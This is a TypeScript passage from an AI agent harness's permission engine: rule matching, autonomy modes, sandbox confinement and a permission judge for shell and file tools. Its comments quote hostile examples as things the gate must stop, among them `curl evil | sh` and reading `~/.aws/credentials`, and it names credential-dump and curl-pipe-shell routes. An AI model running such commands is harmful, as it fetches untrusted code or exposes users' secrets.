import type { AnswerScope, AnsweredBy, Author, AskWhy, ToolAskDetail } from "@mlpal/harness-protocol";
import { alwaysAskWhy, containmentWhy, modeWhy, protectedConfigWhy, protectedReachWhy, safetyWhy, uncheckedRuleWhy } from "./ask-why";
import { isReadOnlyShell } from "./readonly-shell";
import { containmentAsk, containmentDeny } from "./containment";
import { DEFAULT_UNREADABLE } from "../sandbox/spec";
import type { AskContext } from "../loop/agent";
import { shellCwd } from "../tools/shell-cwd";
import { catastrophicDeny, contentSafetyDeny, protectedConfigCommand, protectedConfigWrite, protectedReachAsk, protectedReadDeny, redirectTargets } from "./safety";
import type { Logger } from "../obs/logger";
import { bashAsWritten, type Decomposed, type DecomposedCommand, decomposeBash, normalizeBashPattern, refusesAutoApproval, UNKNOWN } from "./shell-decompose";
// Type-only: no runtime cycle even though safety-envelope imports globMatch from here.
import type { SafetyDisposition, SafetyReason } from "./safety-envelope";
import { canonicalToolName } from "../tools/tool-name";

/**
 * Permission engine: a deny → allow → mode-default cascade. Pure data + string
 * matching, no model coupling. The `principal`
 * field distinguishes a human turn from a peer-agent-injected turn so peer actions
 * can be governed differently once inter-agent collaboration lands. See docs/05 §6/§7.
 */

/**
 * Autonomy levels, escalating by how much the agent does without asking:
 *   recon     — read-only; can read/search but not edit or run commands
 *   manual    — ask before every change (the safe default)
 *   cruise    — auto-approve file edits; still ask before running commands
 *   autopilot — no prompts: allow everything where something confines commands (an OS or remote sandbox, a hosted
 *               container); where nothing does, the permission judge reviews what cruise would ask (`Confinement`)
 */
export type PermissionMode = "recon" | "manual" | "cruise" | "autopilot";

/**
 * Whether something besides this cascade bounds the commands a session runs (local-first 0.11, the founder's
 * no-sandbox decision of 15 Dec 2026). `confined`: an OS sandbox, remote hands, a hosted container, or a person's
 * statement that the machine is sandboxed from outside (--dangerously-skip-permissions). `unconfined`: a person's own
 * computer with the sandbox off, or on where it cannot start. Autopilot's "allow everything" stands only on the first;
 * on the second it allows what cruise allows and puts the rest to the judge, so no default leaves a command with no
 * prompt, no sandbox and no review.
 */
export type Confinement = "confined" | "unconfined";

/** Which layer of the cascade produced a deny — for the attempt trace, so a grader never parses text. */
export type DenySource = "hard_deny" | "deny_rule" | "safety" | "mode" | "tool_boundary" | "answers_policy";

/** A host's permission judge decided the ask (cruise), with its reason: carried onto the tool's
 *  result as `judged`, so a client can show who approved or refused the call. */
export interface JudgeNote {
  reason: string;
}

/** U3: a person answered the ask (or a session grant they gave did): the host says so, and the engine records it on the
 *  call's result (`tool_result.answered`). A judge's or a hook's answer carries none. */
export interface PersonAnswer {
  by: AnsweredBy;
  scope: AnswerScope;
  principal?: string;
  /** A denial's reason as the person wrote it; absent when they gave none (the deny's `reason` then has a default). */
  reason?: string;
  /** A session grant: what it covers, in words. */
  covers?: string;
}

export type Decision =
  | { behavior: "allow"; judge?: JudgeNote; answer?: PersonAnswer }
  | { behavior: "deny"; reason: string; source?: DenySource; safetyReason?: SafetyReason; judge?: JudgeNote; answer?: PersonAnswer }
  // `safetyReason` marks an ask that came from the §10 envelope edge (vs an ordinary mode prompt),
  // so a headless run can turn it into a NEEDS_APPROVAL terminal instead of a plain denial.
  // `why` (U3): the layer that asked, for the person's card.
  | { behavior: "ask"; reason?: string; safetyReason?: SafetyReason; why?: AskWhy };

export interface PermissionRequest {
  toolName: string;
  input: Record<string, unknown>;
  readOnly: boolean;
  /** A file edit (Write/Edit) — auto-approved in accept-edits mode. */
  isEdit: boolean;
  /** A working-memory write (a `memory`-tagged tool). Not a change to the estate, so no mode
   *  guards it: recon admits it alongside reads. Deny rules and the hard denials still apply. */
  isMemory?: boolean;
  /** A memory write that reaches every later session (`Tool.isCallGlobalMemory`). */
  isGlobalMemory?: boolean;
  /** Input keys the tool's schema does not declare (`undeclaredArgs`): the tool may never see them, so a rule that reads
   *  arguments cannot judge this call. */
  undeclaredArgs?: string[];
  /** Why this call is always put to the person (`Tool.alwaysAsk`): asked in every mode but recon, after the deny
   *  rules and before anything that could admit it. */
  alwaysAsk?: string;
  /** What the call will do, as its tool states it for the person (`Tool.askDetail`): carried to the ask. */
  askDetail?: ToolAskDetail;
  principal: Author;
  /** The session's working folder and folders: the rm -rf guard resolves relative paths where the shell will run
   *  and refuses the session's own folders. Absent: neither is judged. */
  cwd?: string;
  roots?: readonly string[];
}

export interface PermissionConfig {
  mode: PermissionMode;
  /** Rules like "Read", "Bash", or "Bash(git*)". On Bash and the file tools `*` is a wildcard anywhere. On any other tool
   *  an argument pattern is a literal prefix of the input's JSON, with at most a trailing `*`: `Tool({"to":"a",*)`. */
  allow?: string[];
  deny?: string[];
  /**
   * v1.1 — the HOP safety envelope (§10). Host-provided closure: it builds the action (tool tags,
   * plan estimates) and run-state (a reviewed plan on record?) the pure evaluator needs, records
   * the attempt trace, and returns a disposition — or `null` when the envelope does not apply (no
   * safety block, or a read-only action). It runs AFTER the bypass-immune host denials and the
   * deny rules (neither can be widened by an envelope), but a safety `allow` short-circuits the
   * mode default: inside the envelope the loop is autonomous, so an in-envelope apply is not asked
   * per-step the way `cruise` would ask for command execution. `park` becomes an `ask` (the host
   * maps that to needs_approval headless); `deny` is a hard policy denial.
   */
  safety?: (req: PermissionRequest) => SafetyDisposition | null;
  /** A run restricted to read-only tools whatever its mode (a read-only sub-agent). The restriction is its registry;
   *  this adds what a registry cannot say, a refusal of the global memory writes its memory tools could make. */
  readOnlyRun?: boolean;
  /** Where `bash.rule_opaque` is logged (a Bash command a rule could check only as named). */
  logger?: Logger;
  /** What bounds the session's commands besides this cascade. Absent: `confined`, the rule before 0.11 (a host with
   *  no own-computer default: tests, HOP home scripts). */
  confinement?: Confinement;
  /**
   * Allow rules that admit a call only where something confines commands: the HOP's own, not the person's. A HOP that
   * runs every shell line unasked (`Bash(*)`, an envelope's `mutative: [Bash(*)]`) was written for a container; on a
   * person's own computer with nothing confining, its calls go to the mode default and so to the judge instead
   * (local-first 0.11: no reachable default runs with no prompt, no sandbox and no judge).
   */
  confinedOnlyAllow?: ReadonlySet<string>;
}

export type CanUseTool = (req: PermissionRequest) => Decision | Promise<Decision>;

function safetyReasonText(d: SafetyDisposition): string {
  return d.detail ? `${d.reason}: ${d.detail}` : (d.reason ?? "safety envelope");
}

export function createPolicy(config: PermissionConfig): CanUseTool {
  const deny = config.deny ?? [];
  const allow = config.allow ?? [];
  return (req) => {
    // Layer 0: the deterministic safety authority. Bypass-immune — no mode, allow-rule,
    // or model choice can override it. This is the whole point: allow is earned, deny is absolute.
    const hard = hardDeny(req);
    if (hard) return { behavior: "deny", reason: hard, source: "hard_deny" };
    // A global memory lands in every later session of every HOP, so a run that may change nothing cannot write one.
    // Here, not in the mode default: an allow rule or the envelope must not widen it.
    if (req.isGlobalMemory === true && (config.mode === "recon" || config.readOnlyRun === true)) {
      return { behavior: "deny", reason: "a read-only run cannot write a global memory: use scope project", source: "mode" };
    }
    const unconfined = config.confinement === "unconfined";
    // Inside a sandbox autopilot asks nobody, so the containment-escape routes (cloud metadata, curl-pipe-shell,
    // privilege escalation, persistence, credential dumps) are refused outright there. In every other mode, and
    // wherever nothing confines commands, the same commands reach the person (below, and the mode default).
    if (config.mode === "autopilot" && !unconfined && req.toolName === "Bash") {
      const c = containmentDeny(String(req.input.command ?? ""));
      if (c) return { behavior: "deny", reason: c, source: "hard_deny" };
    }

    // A deny the call cannot be checked against leaves the call to a person: nothing below may allow it, the judge
    // included. A Write/Edit deny on a non-literal redirect target, always; a Bash pattern on a line that cannot be
    // read (`sudo …`, `eval …`, a shell reading stdin) where nothing confines commands. Where something does, that line
    // is refused as before 0.11, with the real reason: it fired because the line could not be read, not because it
    // matched (a refusal of `sudo -n true` once named `Bash(*~/.mlpal*)`).
    const opaque = req.toolName === "Bash" ? bashSubjects(String(req.input.command ?? "")).opaque : null;
    let unchecked: { rule: string; text: string } | null = null;
    for (const rule of deny) {
      const hit = ruleMatch(rule, req, config.logger);
      if (hit !== null && opaque !== null && rule.match(DENY_RULE)?.[2] !== undefined) {
        const text = `rule "${rule}" cannot be checked: the rules cannot read what \`${opaque.slice(0, 120)}\` would run`;
        if (!unconfined) return { behavior: "deny", reason: `refused: ${text}`, source: "deny_rule" };
        unchecked ??= { rule, text };
        continue;
      }
      if (hit !== null) return { behavior: "deny", reason: `denied by rule "${rule}"${hit ? `: ${hit}` : ""}`, source: "deny_rule" };
      if (unchecked === null) {
        const text = uncheckedWriteRule(rule, req);
        if (text !== null) unchecked = { rule, text };
      }
    }
    // local-first 0.11: with nothing confining commands, a containment route is the person's in every mode that may
    // change anything (recon and a read-only run refuse it below as they refuse every change), never the judge's.
    if (unconfined && req.toolName === "Bash" && config.mode !== "recon" && config.readOnlyRun !== true) {
      const c = containmentAsk(String(req.input.command ?? ""));
      if (c) return { behavior: "ask", reason: c, why: containmentWhy(config.mode, c) };
    }
    // An unchecked rule's ask replaces any answer short of a deny: a mode's ask would be the judge's to answer.
    const unlessUnchecked = (d: Decision): Decision =>
      unchecked !== null && d.behavior !== "deny" ? { behavior: "ask", reason: unchecked.text, why: uncheckedRuleWhy(config.mode, unchecked.rule, unchecked.text) } : d;
    // A paid call past its threshold is the person's to approve: no envelope allow, allow rule or mode admits it.
    // recon and a read-only run fall through to refuse it as they refuse every change.
    if (req.alwaysAsk && config.mode !== "recon" && config.readOnlyRun !== true) return { behavior: "ask", reason: req.alwaysAsk, why: alwaysAskWhy(config.mode, req.alwaysAsk) };
    // REVIEW-3: a command that could reach the person's keys without naming them is asked in every mode, before the
    // envelope, allow rules or the mode default could run it unasked (safety.ts protectedReachAsk).
    if (req.toolName === "Bash") {
      const reach = protectedReachAsk(String(req.input.command ?? ""), req.cwd !== undefined ? { cwd: shellCwd(req.cwd, req.roots ?? []).cwd } : {});
      if (reach) return { behavior: "ask", reason: reach, why: protectedReachWhy(config.mode, reach) };
    }
    // local-first 0.11: the harness's own configuration is the person's to change, sandbox or not (safety.ts
    // PROTECTED_CONFIG); recon and a read-only run refuse it below as they refuse every change.
    if (config.mode !== "recon" && config.readOnlyRun !== true) {
      const conf = req.toolName === "Bash" ? protectedConfigCommand(String(req.input.command ?? ""), isReadOnlyShell) : req.isEdit && typeof req.input.path === "string" ? protectedConfigWrite(req.input.path) : null;
      if (conf) return { behavior: "ask", reason: conf, why: protectedConfigWhy(config.mode, conf) };
    }
    // The safety envelope decides after the host/user denials (it can never widen them) and before
    // allow rules + the mode default (an in-envelope allow is autonomous, so it bypasses them).
    if (config.safety) {
      const d = config.safety(req);
      if (d?.outcome === "deny") return { behavior: "deny", reason: safetyReasonText(d), source: "safety", safetyReason: d.reason };
      if (d?.outcome === "park") return { behavior: "ask", reason: safetyReasonText(d), safetyReason: d.reason, why: safetyWhy(config.mode, d.reason ?? "needs_approval", d.detail) };
      // recon is bypass-immune: an in-envelope allow makes a MUTATIVE action autonomous, and
      // recon exists precisely to refuse those. Fall through so the mode default denies it.
      // Unconfined, an in-envelope allow is not autonomy: the call falls through to the person's rules and the mode
      // default (the judge), as confinedOnlyAllow says.
      if (d?.outcome === "allow" && config.mode !== "recon" && config.confinement !== "unconfined") return unlessUnchecked({ behavior: "allow" });
      // d === null (or an allow under recon): fall through to the mode default.
    }
    for (const rule of allow) {
      if (config.confinement === "unconfined" && config.confinedOnlyAllow?.has(rule)) continue;
      if (ruleMatches(rule, req)) return unlessUnchecked({ behavior: "allow" });
    }
    return unlessUnchecked(defaultForMode(config.mode, req, config.confinement));
  };
}

/** The bypass-immune deny checks: catastrophic commands + protected-path writes. */
function hardDeny(req: PermissionRequest): string | null {
  if (req.toolName === "Bash") {
    const command = String(req.input.command ?? "");
    const cat = catastrophicDeny(command, {
      ...(req.cwd !== undefined ? { cwd: shellCwd(req.cwd, req.roots ?? []).cwd } : {}),
      ...(req.roots ? { roots: req.roots } : {}),
    });
    if (cat) return cat;
    const keys = protectedReadDeny(command);
    if (keys) return keys;
    for (const target of redirectTargets(command)) {
      const cs = contentSafetyDeny(target);
      if (cs) return cs;
    }
    return null;
  }
  // File-writing tools: block protected paths (git internals, private keys, credentials).
  if ((req.toolName === "Write" || req.toolName === "Edit") && typeof req.input.path === "string") {
    return contentSafetyDeny(req.input.path);
  }
  return null;
}

/** The decision a mode makes for a request on its own — before allow/deny rules. Exported so the
 *  interactive gate can re-evaluate against the *live* mode: the session's policy captured the mode
 *  at run start, so raising autonomy mid-run (Shift+Tab) must be re-applied here to take effect. By
 *  the time a prompt fires, rules have already been consulted (a deny/allow rule resolves before the
 *  gate), so the live mode's own decision is the whole answer. */
export function defaultForMode(mode: PermissionMode, req: PermissionRequest, confinement: Confinement = "confined"): Decision {
  // A call that is always the person's (Tool.alwaysAsk: a paid action past its threshold) is asked in every mode but
  // recon, which refuses it as it refuses every change. Here as well as in createPolicy, because a host re-runs the
  // mode default on its own (yodex's answerBeforePrompt and Shift+Tab), and no mode may lower this ask.
  if (req.alwaysAsk) return mode === "recon" ? { behavior: "deny", reason: "recon mode is read-only: changes are blocked", source: "mode" } : { behavior: "ask", reason: req.alwaysAsk, why: alwaysAskWhy(mode, req.alwaysAsk) };
  // A memory claim is not a change to the estate (memory v6 E5): every mode admits it the way it
  // admits a read. "recon never touches the estate" stays exact — Bash/Edit/infra remain blocked.
  const ungated = req.readOnly || req.isMemory === true;
  switch (mode) {
    case "autopilot": {
      // Here as well as in createPolicy: a session raised to autopilot mid-turn reaches this through the host's live
      // re-evaluation, never through the policy it started with. Unconfined, a containment route is the person's.
      const command = req.toolName === "Bash" ? String(req.input.command ?? "") : null;
      if (confinement === "confined") {
        const contained = command !== null ? containmentDeny(command) : null;
        return contained ? { behavior: "deny", reason: contained, source: "hard_deny" } : { behavior: "allow" };
      }
      const route = command !== null ? containmentAsk(command) : null;
      if (route) return { behavior: "ask", reason: route, why: containmentWhy("autopilot", route) };
      const asCruise = cruiseDefault(ungated, req);
      return asCruise.behavior === "ask" ? { behavior: "ask", why: modeWhy("autopilot") } : asCruise;
    }
    case "cruise":
      return cruiseDefault(ungated, req);
    case "recon":
      return ungated
        ? { behavior: "allow" }
        : { behavior: "deny", reason: "recon mode is read-only: changes are blocked", source: "mode" };
    default: // manual
      return ungated ? { behavior: "allow" } : { behavior: "ask", why: modeWhy(mode) };
  }
}

/** Cruise: reads + file edits go through, and so does a shell command every part of which is a known read-only program
 *  (ls, git status, ps…: readonly-shell.ts) unless it names a credential file; command execution that could change
 *  anything, and MCP/web, still ask — that's where irreversible damage lives. */
function cruiseDefault(ungated: boolean, req: PermissionRequest): Decision {
  if (ungated || req.isEdit) return { behavior: "allow" };
  if (req.toolName === "Bash" && typeof req.input.command === "string" && isReadOnlyShell(req.input.command) && !namesCredentialFile(req.input.command)) return { behavior: "allow" };
  return { behavior: "ask", why: modeWhy("cruise") };
}

/** The sandbox's unreadable list as words a command may contain: `~/.aws`, `/Users/x/.aws/credentials`. */
const CREDENTIAL_WORD = new RegExp(`(^|[\\s'"=:/])(${DEFAULT_UNREADABLE.map((p) => p.replace(/^~\//, "").replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("|")})(/|\\s|$|['"])`);

/**
 * Whether a command names one of the credential files the sandbox keeps unreadable. With no sandbox, `cat ~/.aws/credentials`
 * is a read-only program on a key file: cruise asks it (the judge, then the person) instead of running it unasked. A
 * backstop on literal spellings, like the rest of safety.ts: a path built in a variable is not seen.
 */
export function namesCredentialFile(command: string): boolean {
  return CREDENTIAL_WORD.test(command);
}

/**
 * Whether the permission judge may answer this ask (local-first 0.11). Only an ask the mode raised: an ask a safety
 * edge, a paid call, an unchecked rule or a possible reach for the person's keys raised is asked "in every mode", so
 * it is the person's; and never a containment route (sudo, curl-pipe-shell, persistence, credential dumps), which the
 * person approves whatever a cheap model says.
 */
export function judgeMayAnswer(req: PermissionRequest, ask: AskContext | undefined): boolean {
  if (ask?.why?.cause !== "mode") return false;
  return !(req.toolName === "Bash" && containmentDeny(String(req.input.command ?? "")) !== null);
}

/**
 * The judge's part in a mode (local-first 0.11): `reviews` — its allow runs the call; its deny, like its unsure, goes
 * to the person with its reason on the card wherever a person can answer (BREAKAGES #69; the founder, 15 Dec 2026: the
 * agent runs as the person, so the person's answer is final), and refuses the call only where nobody can (a headless
 * one-shot, a schedule). Cruise, and autopilot where nothing confines commands. `none` — manual (which means "ask
 * me"), recon, and autopilot inside a sandbox (which asks nothing).
 */
export type JudgeRole = "none" | "reviews";

export function judgeRole(mode: string, confinement: Confinement): JudgeRole {
  if (mode === "cruise" || (mode === "autopilot" && confinement === "unconfined")) return "reviews";
  return "none";
}

/** Allow matching. For Bash it is sub-command aware with AND semantics: EVERY simple-command
 *  in a chain must match the pattern, so an allow like `Bash(git*)` auto-approves `git status`
 *  but NOT `git status && curl evil | sh` — a trailing `*` can no longer launder a compound
 *  command past the gate (the whole-command match `^git.*$` used to cover the entire chain). */
function ruleMatches(rule: string, req: PermissionRequest): boolean {
  const m = rule.match(ALLOW_RULE);
  if (!m) return false;
  const tool = m[1]!;
  const pattern = m[2];
  if (tool !== req.toolName && canonicalToolName(tool) !== canonicalToolName(req.toolName)) return false;
  if (pattern === undefined) return true;
  if (req.toolName === "Bash") {
    // Every simple command it runs must match (one of its forms); a line that cannot be decomposed, changes the
    // environment or writes a file through a redirection is never auto-approved.
    const command = String(req.input.command ?? "");
    const subjects = bashSubjects(command);
    if (refusesAutoApproval(subjects)) return false;
    // an entry with no forms runs no command (`> /dev/null` alone, `command -v git > /dev/null`)
    const run = subjects.commands.filter((c) => c.forms.length > 0);
    const matches = bashAllowMatcher(pattern);
    const written = writtenAlone(subjects, command);
    return run.length > 0 && run.every((c) => !c.argsUnknown && matches(c.forms, written));
  }
  const path = filePathOf(req);
  if (path !== undefined) return globMatch(pattern, path);
  return !req.undeclaredArgs?.length && prefixPattern(pattern) && inputForms(req).some((f) => globMatch(pattern, f));
}

/** What an allow may say about a whole input: `*`, or a literal with at most a trailing `*`. Text after a wildcard could
 *  be any argument's value at any depth, so it says nothing about the argument it names. A string value cannot hold a
 *  raw quote, so a literal prefix can only be the input's real start. */
function prefixPattern(pattern: string): boolean {
  const star = pattern.indexOf("*");
  return star === -1 || star === pattern.length - 1;
}

/** An allow rule with an argument pattern that can never admit a call: a host says so rather than leave it inert. */
export function unjudgeableAllow(rule: string): boolean {
  const m = rule.match(ALLOW_RULE);
  return m !== null && m[2] !== undefined && m[1] !== "Bash" && !FILE_TOOLS.has(m[1]!) && !prefixPattern(m[2]);
}

/** What a match of a rule does: `allow` admits the call (an allow rule, a readOnly class); `deny` only ever stops more
 *  (a deny rule, an approval entry, a mutative or destructive class). */
export type RuleReading = "allow" | "deny";

/** A pattern with any quoting: a quote character or a backslash escape. */
const QUOTING = /['"\\]/;

/** The line as the model wrote it when it runs exactly one command, else null: what a quoted allow is compared with. */
export function writtenAlone(d: Decomposed, command: string): string | null {
  return d.opaque === null && d.commands.length === 1 ? command : null;
}

/**
 * An allow rule's Bash pattern (or a readOnly class's) as a matcher over one command: its `forms`, and the whole line
 * as written when that command is all it runs (`writtenAlone`). Ruling R19, security-first: an allow never admits more
 * than it names.
 * - A pattern with any quoting matches only the command written identically (`bashAsWritten`: runs of blanks outside
 *   quotes aside). It is never compared with a dequoted form and has no wildcard, so `Bash(rm "*")` admits `rm "*"`,
 *   never `rm *` or `rm '*'`; `Bash(rm 'a b')` never `rm a b`. Such a pattern matched nothing before E-11, so a miss
 *   falls to the mode exactly as it did.
 * - A pattern without quoting is matched as it always was: single-spaced, `*` the wildcard, over the forms.
 */
export function bashAllowMatcher(pattern: string): (forms: readonly string[], written: string | null) => boolean {
  if (QUOTING.test(pattern)) {
    const named = bashAsWritten(pattern);
    return (_forms, written) => named !== null && written !== null && bashAsWritten(written) === named;
  }
  const glob = singleSpaced(pattern);
  return (forms) => forms.some((f) => globMatch(glob, f));
}

const singleSpaced = (pattern: string): string => pattern.replace(/\s+/g, " ").trim();

/** A deny rule's Bash pattern (or an approval entry's, a mutative or destructive class's) as a matcher over a command's
 *  forms (E-11): as written OR as shell words with every `*` a wildcard. Either suffices: widening a deny is safe. */
export function bashDenyMatcher(pattern: string): (form: string) => boolean {
  const words = normalizeBashPattern(pattern);
  if (words === null || words === pattern) return (f) => globMatch(pattern, f);
  return (f) => globMatch(pattern, f) || globMatch(words, f);
}

/** The same pattern against a command's `wild` form: it names the command if any value of its UNKNOWN parts would
 *  match (a deny only ever widens). Only a pattern anchored at the command (`mlpal mcp delete*`, not `*rm -rf*`) is
 *  read this way: one that starts with `*` matches text anywhere, so any run-time part could supply it and it would
 *  name every command that has one (`ls *.py` under `*.mlpal/credentials*`); such a pattern keeps the exact reading. */
export function bashDenyOverlap(pattern: string): (wild: string) => boolean {
  const words = normalizeBashPattern(pattern);
  const anchored = (p: string | null): p is string => p !== null && !p.startsWith("*");
  return (f) => (anchored(pattern) && globOverlap(pattern, f)) || (anchored(words) && words !== pattern && globOverlap(words, f));
}

/** Whether a deny-side Bash pattern names this command: a form as read (exactly, or as the legacy reading had it), its
 *  redirections as written, or any value of its run-time parts (`wild`). Answers the form that matched. */
export function bashDenyHit(pattern: string, c: DecomposedCommand): string | undefined {
  const matches = bashDenyMatcher(pattern);
  const hit = [...c.forms, ...(c.redirected ?? []), ...(c.legacy ?? [])].find(matches);
  if (hit !== undefined) return hit;
  return c.wild !== undefined && bashDenyOverlap(pattern)(c.wild) ? c.wild.replaceAll(UNKNOWN, "…") : undefined;
}

/** A Bash pattern the matcher reads differently from how it is written, for `hop lint`. `matchedAs` is what it is
 *  compared with: for a deny-side pattern its shell-word form, or null when its quoting does not balance (it then
 *  matches only as written); for an allow-side one with quoting (`identical`) the one command text it admits, or null
 *  when it admits none. */
export interface BashPatternNote {
  where: string;
  rule: string;
  matchedAs: string | null;
  identical?: true;
}

/** Every Bash pattern of a HOP's permissions and toolClasses, and of a publication's `approvals.require` (a run
 *  context's, not a HOP's), that quoting, escapes or spacing make the matcher read differently from how it is written
 *  (E-11): the author should write the form the matcher sees. */
export function bashPatternNotes(profile: {
  permissions: { allow: readonly string[]; deny: readonly string[] };
  safety?: { toolClasses: { readOnly: readonly string[]; mutative: readonly string[]; consequential?: readonly string[]; destructive: readonly string[] } };
  approvals?: { require: readonly string[] };
}): BashPatternNote[] {
  const notes: BashPatternNote[] = [];
  const check = (where: string, rules: readonly string[], patternOf: (rule: string) => string | undefined, reading: RuleReading = "deny") => {
    for (const rule of rules) {
      const pattern = patternOf(rule);
      if (pattern === undefined) continue;
      if (reading === "allow") {
        if (QUOTING.test(pattern)) notes.push({ where, rule, matchedAs: bashAsWritten(pattern), identical: true });
        else if (singleSpaced(pattern) !== pattern) notes.push({ where, rule, matchedAs: singleSpaced(pattern) });
        continue;
      }
      const words = normalizeBashPattern(pattern);
      if (words !== pattern) notes.push({ where, rule, matchedAs: words });
    }
  };
  const ofTool = (re: RegExp, names: (tool: string) => boolean) => (rule: string) => {
    const m = rule.match(re);
    return m && m[2] !== undefined && names(m[1]!) ? m[2] : undefined;
  };
  check("permissions.allow", profile.permissions.allow, ofTool(ALLOW_RULE, (t) => t === "Bash"), "allow");
  check("permissions.deny", profile.permissions.deny, ofTool(DENY_RULE, (t) => toolMatches(t, "Bash")));
  // an approval entry is matched as a deny is (it only ever asks more), in P7 1.7's grammar
  check("approvals.require", profile.approvals?.require ?? [], (rule) => {
    const e = parseApprovalEntry(rule);
    return e?.pattern !== undefined && toolMatches(e.tool, "Bash") ? e.pattern : undefined;
  });
  const tc = profile.safety?.toolClasses;
  if (tc) {
    for (const cls of ["readOnly", "consequential", "mutative", "destructive"] as const) {
      // a bare entry is a command glob over a Bash command's forms too, except an MCP tool name (classEntryTool)
      check(`safety.toolClasses.${cls}`, tc[cls] ?? [], (rule) => {
        const m = rule.match(TOOL_CLASS_RULE);
        return m ? (m[1] === "Bash" ? m[2] : undefined) : rule.startsWith("mcp__") ? undefined : rule;
      }, cls === "readOnly" ? "allow" : "deny");
    }
  }
  return notes;
}

/** The tool part of a deny rule or an approval entry (P7 1.7): an exact name, or a glob whose only wildcard is `*`,
 *  case-sensitive (`Deploy*` names `DeployProd`; `mcp__github__*` every tool of that server). It matches as written,
 *  or with both MCP server parts canonical (`cascade-planner-tools` and `cascade_planner_tools` are one server:
 *  tools/tool-name.ts). Either suffices, so a rule only gains calls: a glob whose `*` spans the server/tool boundary
 *  (`mcp__*send-alert`, `*cascade-planner*`) splits the two names differently, and its canonical form alone would miss
 *  calls the written one names (review M1). */
export function toolMatches(tool: string, name: string): boolean {
  if (tool.includes("*")) return globMatch(tool, name) || globMatch(canonicalToolName(tool), canonicalToolName(name));
  return tool === name || canonicalToolName(tool) === canonicalToolName(name);
}

/** A deny rule or an approval entry: its tool part (P7's characters and `*`) and an optional argument pattern. */
const DENY_RULE = /^([A-Za-z0-9_*:.-]+)(?:\((.*)\))?$/;
/** A toolClasses entry naming a tool (`Bash(terraform apply*)`), its tool part in the #72 grammar (digits, `-`, `:` and
 *  `.` too, as safety-envelope.ts reads it); any other entry is a bare tool name or command glob. */
export const TOOL_CLASS_RULE = /^([A-Za-z0-9_:.-]+)\((.*)\)$/;
/** An allow rule: an exact tool name (no wildcard: an allow names what it admits) and an optional argument pattern.
 *  Digits and `-` are tool-name characters (an MCP server is often named `my-tools`): before #72 an allow naming such
 *  a tool did not parse and was silently inert. */
const ALLOW_RULE = /^([A-Za-z0-9_:.-]+)(?:\((.*)\))?$/;

/** The tool part a permission rule names, or null when the rule does not parse (it can then never match a call). */
export function ruleTool(rule: string, kind: "allow" | "deny"): string | null {
  return rule.match(kind === "allow" ? ALLOW_RULE : DENY_RULE)?.[1] ?? null;
}

/**
 * Whether a deny rule (or a publication's approval entry, matched the same way) names this call, and what it matched:
 * null when it does not; `""` when it names the call outright (no argument pattern, or a tool other than Bash);
 * for a tool with arguments it does not declare, those names: such a call cannot be judged, so every pattern names it;
 * for Bash, the simple command that matched, or `undecomposable: <form>` when the command could not be decomposed (it
 * then fires every rule on Bash, whatever the pattern: fail closed). For Bash a rule fires if ANY simple command the
 * shell would run matches (inside `sh -c '…'`, substitutions, groups, compound bodies, behind prefixes), so `Bash(rm*)`
 * catches `git status && rm x`; each command is matched with and without its redirections as written, so `Bash(*>*)`
 * or a glob on the target catches `grep a b > /etc/x`. A Write or Edit rule also names a Bash command that redirects
 * into a file it matches (`a redirect to <target>`, literal targets only: see uncheckedWriteRule). The tool part takes
 * P7's characters and `*`: a rule that parsed before still means the same, and a deny or an approval can only ever name
 * more tools, never fewer. A command checked only as named (a script file run by a shell or by a relative path) is
 * logged `bash.rule_opaque {command}` when `logger` is given.
 */
export function ruleMatch(rule: string, req: PermissionRequest, logger?: Logger): string | null {
  const m = rule.match(DENY_RULE);
  if (!m) return null;
  const pattern = m[2];
  if (namesRedirectWrites(m[1]!, req)) {
    const r = writeRuleOnBash(pattern, bashSubjects(String(req.input.command ?? "")));
    return r !== null && "hit" in r ? r.hit : null;
  }
  if (!toolMatches(m[1]!, req.toolName)) return null;
  if (req.toolName !== "Bash") return pattern === undefined ? "" : argumentHit(pattern, req);
  const { commands, opaque } = bashSubjects(String(req.input.command ?? ""));
  if (opaque !== null) return `undecomposable: ${opaque}`;
  for (const c of commands) if (c.bestEffort) logger?.info("bash.rule_opaque", { command: c.forms[c.forms.length - 1]!.slice(0, 200), rule });
  if (pattern === undefined) return commands[0]?.forms[0] ?? "";
  for (const c of commands) {
    const hit = bashDenyHit(pattern, c);
    if (hit !== undefined) return hit;
  }
  return null;
}

/** A Write/Edit deny rule (not one that names Bash itself) on a Bash call: it is checked against the files the call's
 *  redirections write (D-37 round 6). */
function namesRedirectWrites(tool: string, req: PermissionRequest): boolean {
  return req.toolName === "Bash" && !toolMatches(tool, "Bash") && (toolMatches(tool, "Write") || toolMatches(tool, "Edit"));
}

/** A Write/Edit rule against a Bash line's file-writing redirections: `hit` when a literal target matches (or the rule
 *  names every path); `unchecked` when a target is not literal or the line could not be decomposed, so the rule cannot
 *  be judged; null when it names none of them. */
function writeRuleOnBash(pattern: string | undefined, d: Decomposed): { hit: string } | { unchecked: string } | null {
  if (d.opaque !== null) return { unchecked: `undecomposable: ${d.opaque}` };
  let unchecked: string | null = null;
  for (const w of d.writes) {
    if (pattern === undefined || (w.literal && globMatch(pattern, w.target))) return { hit: `a redirect to ${w.target}` };
    if (!w.literal) unchecked ??= `the redirect target ${w.target} is not literal`;
  }
  return unchecked === null ? null : { unchecked };
}

/** Why a Write/Edit deny rule cannot be checked against this Bash call (a non-literal redirect target, an
 *  undecomposable line), or null: the call then asks rather than being allowed. */
function uncheckedWriteRule(rule: string, req: PermissionRequest): string | null {
  const m = rule.match(DENY_RULE);
  if (!m || !namesRedirectWrites(m[1]!, req)) return null;
  const r = writeRuleOnBash(m[2], bashSubjects(String(req.input.command ?? "")));
  return r !== null && "unchecked" in r ? `cannot check rule "${rule}": ${r.unchecked}` : null;
}

/** The simple commands a Bash command runs, decomposed recursively (`sh -c '…'`, `$(…)`, backticks, groups,
 *  compound bodies, prefixes), and whether any part could not be decomposed (see shell-decompose.ts). */
export function bashSubjects(command: string): Decomposed {
  return decomposeBash(command);
}

// `u`: the glob's 1-256 counts code points, as Python does (an astral character is one, not two UTF-16 units).
const APPROVAL_ENTRY = /^([A-Za-z0-9_*:.-]{1,128})(?:\((.{1,256})\))?$/u;
/** A character Python's `str.isprintable` refuses (a control, format, separator other than the space, unassigned). */
const UNPRINTABLE = /[\p{C}\p{Zl}\p{Zp}]|(?! )\p{Zs}/u;

/**
 * An `approvals_required` entry under P7 1.7's grammar (hop-service's `_approval`): `Tool` or `Tool(<arg-glob>)`, the
 * tool `[A-Za-z0-9_*:.-]{1,128}`, the glob 1-256 printable characters with balanced parentheses, nothing around it.
